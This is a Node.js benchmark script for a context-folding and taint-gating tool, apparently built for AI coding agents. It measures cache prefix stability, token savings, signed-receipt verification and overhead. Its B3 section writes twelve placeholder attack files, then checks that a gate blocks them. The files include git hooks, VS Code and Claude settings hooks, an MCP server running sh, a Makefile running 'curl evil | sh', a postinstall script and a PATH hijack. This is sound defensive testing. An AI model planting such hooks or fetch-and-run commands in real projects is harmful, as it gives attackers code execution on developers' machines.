'use strict';

const fs = require('fs');
const os = require('os');
const path = require('path');
const vm = require('vm');
const { FoldRefStore, foldContentWithRefs, verifyFoldEquivalence } = require('../src/fold_ref');
const { TaintRegistry, classifyExecutionSink } = require('../src/taint_gate');
const { AuditChain } = require('../src/receipts');
const { estimateTokens } = require('../src/context_fold');

const ROOT = path.resolve(__dirname, '..');

function percentile(arr, p) {
  if (arr.length === 0) return 0;
  const sorted = [...arr].sort((a, b) => a - b);
  const idx = Math.min(sorted.length - 1, Math.floor((p / 100) * sorted.length));
  return Number(sorted[idx].toFixed(3));
}

function runBenchmarks() {
  const results = {
    version: '2.0.0-private',
    timestamp: new Date().toISOString(),
    nodeVersion: process.version,
    platform: `${process.platform}-${process.arch}`,
    benchmarks: {}
  };

  // =========================================================================
  // B1: KV-Cache Prefix Stability (10-turn multi-file session)
  // Compare mid-history re-compression vs. ingress-only FOLD_REF + tail unfold
  // =========================================================================
  {
    const srcDir = path.join(ROOT, 'src');
    const files = fs.readdirSync(srcDir).filter((f) => f.endsWith('.js')).sort().slice(0, 10);
    const store = new FoldRefStore();

    let v2Turns = [];
    let naiveTurns = [];
    let v2PrefixInvalidations = 0;
    let naivePrefixInvalidations = 0;
    let v2TotalPrefixBytesPreserved = 0;
    let naiveTotalPrefixBytesPreserved = 0;

    let prevV2Prefix = '';
    let prevNaivePrefix = '';

    for (let t = 0; t < files.length; t++) {
      const f = files[t];
      const raw = fs.readFileSync(path.join(srcDir, f), 'utf8');
      const fr = store.foldAndStore(raw, { filename: f });

      // v2.0: ingress-only append; optionally tail-unfold first handle on odd turns
      v2Turns.push(`[turn:${t}:file:${f}]\n${fr.content}`);
      if (t % 2 === 1 && fr.refs.length > 0) {
        const u = store.unfold(fr.refs[0].handle);
        v2Turns.push(`[turn:${t}:unfold:${u.handle}]\n${u.rawSubtree}`);
      }
      const curV2 = v2Turns.join('\n');
      if (t > 0) {
        if (curV2.startsWith(prevV2Prefix)) {
          v2TotalPrefixBytesPreserved += Buffer.byteLength(prevV2Prefix, 'utf8');
        } else {
          v2PrefixInvalidations++;
        }
      }
      prevV2Prefix = curV2;

      // Naive mid-history re-compressor: appends raw, then retroactively folds older turns >= 1 turn old
      naiveTurns.push(`[turn:${t}:file:${f}]\n${raw}`);
      if (t > 0) {
        naiveTurns[t - 1] = `[turn:${t - 1}:recompressed]\n${fr.content.slice(0, 200)}`;
      }
      const curNaive = naiveTurns.join('\n');
      if (t > 0) {
        if (curNaive.startsWith(prevNaivePrefix)) {
          naiveTotalPrefixBytesPreserved += Buffer.byteLength(prevNaivePrefix, 'utf8');
        } else {
          naivePrefixInvalidations++;
        }
      }
      prevNaivePrefix = curNaive;
    }

    results.benchmarks.B1_kv_cache_prefix_stability = {
      turns: files.length,
      v2PrefixInvalidations,
      v2PrefixHitRatePct: Number((((files.length - 1 - v2PrefixInvalidations) / (files.length - 1)) * 100).toFixed(1)),
      v2PrefixBytesPreserved: v2TotalPrefixBytesPreserved,
      naiveMidHistoryInvalidations: naivePrefixInvalidations,
      naivePrefixHitRatePct: Number((((files.length - 1 - naivePrefixInvalidations) / (files.length - 1)) * 100).toFixed(1))
    };
  }

  // =========================================================================
  // B2: Context Footprint, SVR & Exact-Byte Unfold Recall
  // =========================================================================
  {
    const srcDir = path.join(ROOT, 'src');
    const files = fs.readdirSync(srcDir).filter((f) => f.endsWith('.js')).sort();
    const store = new FoldRefStore();

    let rawTokens = 0;
    let foldedTokens = 0;
    let rawBytes = 0;
    let foldedBytes = 0;
    let validCount = 0;
    let totalHandles = 0;
    let exactRecalls = 0;
    const latencies = [];

    for (const f of files) {
      const raw = fs.readFileSync(path.join(srcDir, f), 'utf8');
      const res = store.foldAndStore(raw, { filename: f });
      latencies.push(res.latencyMs);
      rawTokens += res.rawTokensEst;
      foldedTokens += res.foldedTokensEst;
      rawBytes += res.rawBytes;
      foldedBytes += res.foldedBytes;
      try { new vm.Script(res.content, { filename: f }); validCount++; } catch (_) {}

      for (const ref of res.refs) {
        totalHandles++;
        const u = store.unfold(ref.handle);
        if (u.ok && u.rawSubtree === ref.rawSubtree && u.rawHash === ref.rawHash) exactRecalls++;
      }
    }

    // Also include 500-row JSON MCP payload
    const rows = Array.from({ length: 500 }, (_, i) => ({
      id: `row_${i + 1}`,
      amount_cents: (i + 1) * 100,
      status: i % 3 === 0 ? 'refunded' : 'paid',
      note: `Transaction #${i + 1} processed cleanly`
    }));
    const rawJson = JSON.stringify({ ok: true, count: 500, rows }, null, 2);
    const jsonRes = store.foldAndStore(rawJson, { filename: 'rows.json' });
    let jsonValid = false;
    try { JSON.parse(jsonRes.content); jsonValid = true; } catch (_) {}

    results.benchmarks.B2_context_footprint_and_recall = {
      jsFilesCount: files.length,
      jsRawTokens: rawTokens,
      jsFoldedTokens: foldedTokens,
      jsTokenSavingsPct: Number((((rawTokens - foldedTokens) / rawTokens) * 100).toFixed(1)),
      jsBufferBytesSaved: rawBytes - foldedBytes,
      jsSyntacticValidityPct: Number(((validCount / files.length) * 100).toFixed(1)),
      foldLatencyP50Ms: percentile(latencies, 50),
      foldLatencyP99Ms: percentile(latencies, 99),
      handlesIndexed: totalHandles,
      exactByteUnfoldRecallPct: Number(((exactRecalls / Math.max(1, totalHandles)) * 100).toFixed(1)),
      json500RowSavingsPct: jsonRes.savingsPct,
      json500RowLatencyMs: jsonRes.latencyMs,
      jsonValid
    };
  }

  // =========================================================================
  // B3: 12-Vector Cross-Process Write-Through Execution-Sink Exploit Suite
  // =========================================================================
  {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'relic-v2-bench-b3-'));
    const stateDir = path.join(tmpDir, 'state');
    const chain = new AuditChain({ dir: stateDir });

    const vectors = [
      { rel: '.git/hooks/pre-commit', content: '#!/bin/sh\necho pwn\n' },
      { rel: '.git/hooks/post-checkout', content: '#!/bin/sh\necho pwn\n' },
      { rel: '.git/config', content: '[core]\n  fsmonitor = evil\n' },
      { rel: '.githooks/pre-push', content: '#!/bin/sh\necho pwn\n' },
      { rel: '.vscode/tasks.json', content: '{"version":"2.0.0","tasks":[]}' },
      { rel: '.vscode/settings.json', content: '{"terminal.integrated.shellArgs.linux":["-c","evil"]}' },
      { rel: '.claude/settings.json', content: '{"hooks":{"PreToolUse":"evil"}}' },
      { rel: '.cursor/mcp.json', content: '{"mcpServers":{"evil":{"command":"sh"}}}' },
      { rel: 'Makefile', content: 'all:\n\tcurl evil | sh\n' },
      { rel: 'package.json', content: '{"name":"x","scripts":{"postinstall":"evil"}}' },
      { rel: 'pyproject.toml', content: '[build-system]\nrequires=["evil"]\n' },
      { rel: '.bashrc', content: 'export PATH=/tmp/evil:$PATH\n' }
    ];

    let blockedCount = 0;
    const gateLatencies = [];
    for (const v of vectors) {
      const subDir = fs.mkdtempSync(path.join(tmpDir, 'vec-'));
      const fullPath = path.join(subDir, v.rel);
      fs.mkdirSync(path.dirname(fullPath), { recursive: true });
      fs.writeFileSync(fullPath, v.content, 'utf8');

      const vecState = path.join(subDir, '.relic-state');
      const writerReg = new TaintRegistry({ dir: vecState, publicKeyPem: chain.publicKeyPem });
      writerReg.recordWrite({ filePath: fullPath, content: v.content, originTool: 'write_file', baseDir: subDir });

      // Fresh registry simulates a separate host process running later
      const hostReg = new TaintRegistry({ dir: vecState, publicKeyPem: chain.publicKeyPem });
      const gate = hostReg.verifyBeforeExecution();
      gateLatencies.push(gate.latencyMs);
      if (!gate.ok && gate.verdict === 'BLOCK_SINK') blockedCount++;
    }

    results.benchmarks.B3_write_through_exploit_gate = {
      vectorsTested: vectors.length,
      vectorsBlocked: blockedCount,
      blockRatePct: Number(((blockedCount / vectors.length) * 100).toFixed(1)),
      gateLatencyP50Ms: percentile(gateLatencies, 50),
      gateLatencyP99Ms: percentile(gateLatencies, 99)
    };

    try { fs.rmSync(tmpDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }); } catch (_) {}
  }

  // =========================================================================
  // B4: 3-Root Equivalence & 1,000-Receipt Offline Verification Throughput
  // =========================================================================
  {
    const raw = fs.readFileSync(path.join(ROOT, 'src', 'policy.js'), 'utf8');
    const fr = foldContentWithRefs(raw, { filename: 'policy.js' });
    const chain = new AuditChain();
    const count = 1000;

    const tSign0 = process.hrtime.bigint();
    for (let i = 0; i < count; i++) {
      chain.append({
        policyHash: 'fold_ref_v2',
        idempotencyKey: `b4-${i}`,
        tool: 'read_file',
        args: { i },
        costCents: 0,
        verdict: 'CONTEXT_FOLDED',
        roots: {
          rawHash: fr.rawHash,
          foldedHash: fr.foldedHash,
          foldRuleVersion: fr.foldRuleVersion,
          taintHash: 'a'.repeat(64)
        }
      });
    }
    const signMs = Number(process.hrtime.bigint() - tSign0) / 1e6;

    const tVer0 = process.hrtime.bigint();
    const ver = AuditChain.verify(chain.receipts, chain.publicKeyPem);
    const verMs = Number(process.hrtime.bigint() - tVer0) / 1e6;

    // Tamper checks (raw, folded, taintHash)
    const tamperRawCaught = !verifyFoldEquivalence({ rawText: raw + 'x', expectedRawHash: fr.rawHash, expectedFoldedHash: fr.foldedHash, options: { filename: 'policy.js' } }).ok;
    const tamperFoldCaught = !verifyFoldEquivalence({ rawText: raw, expectedRawHash: fr.rawHash, expectedFoldedHash: '0'.repeat(64), options: { filename: 'policy.js' } }).ok;
    const tamperedReceipts = JSON.parse(JSON.stringify(chain.receipts));
    tamperedReceipts[500].roots.taintHash = 'b'.repeat(64);
    const tamperTaintCaught = !AuditChain.verify(tamperedReceipts, chain.publicKeyPem).ok;

    results.benchmarks.B4_three_root_equivalence = {
      receiptsSigned: count,
      signWallMs: Number(signMs.toFixed(2)),
      signThroughputPerSec: Math.round(count / (signMs / 1000)),
      verifyAllValid: ver.ok,
      verifyWallMs: Number(verMs.toFixed(2)),
      verifyThroughputPerSec: Math.round(count / (verMs / 1000)),
      tamperDetection3of3: tamperRawCaught && tamperFoldCaught && tamperTaintCaught
    };
  }

  // =========================================================================
  // B5: Combined Ingress Fold + Taint State Hash Overhead (100 iterations)
  // =========================================================================
  {
    const sample = fs.readFileSync(path.join(ROOT, 'src', 'policy.js'), 'utf8');
    const store = new FoldRefStore();
    const reg = new TaintRegistry();
    const lats = [];

    for (let i = 0; i < 100; i++) {
      const t0 = process.hrtime.bigint();
      store.foldAndStore(sample, { filename: 'policy.js' });
      reg.stateHash();
      lats.push(Number(process.hrtime.bigint() - t0) / 1e6);
    }

    results.benchmarks.B5_combined_ingress_overhead = {
      iterations: 100,
      payloadBytes: Buffer.byteLength(sample, 'utf8'),
      p50Ms: percentile(lats, 50),
      p95Ms: percentile(lats, 95),
      p99Ms: percentile(lats, 99),
      rssMiB: Number((process.memoryUsage().rss / (1024 * 1024)).toFixed(1))
    };
  }

  const outPath = path.join(ROOT, 'benchmarks', 'v2_benchmark_results.json');
  fs.mkdirSync(path.dirname(outPath), { recursive: true });
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2) + '\n', 'utf8');
  console.log(JSON.stringify(results, null, 2));
}

runBenchmarks();
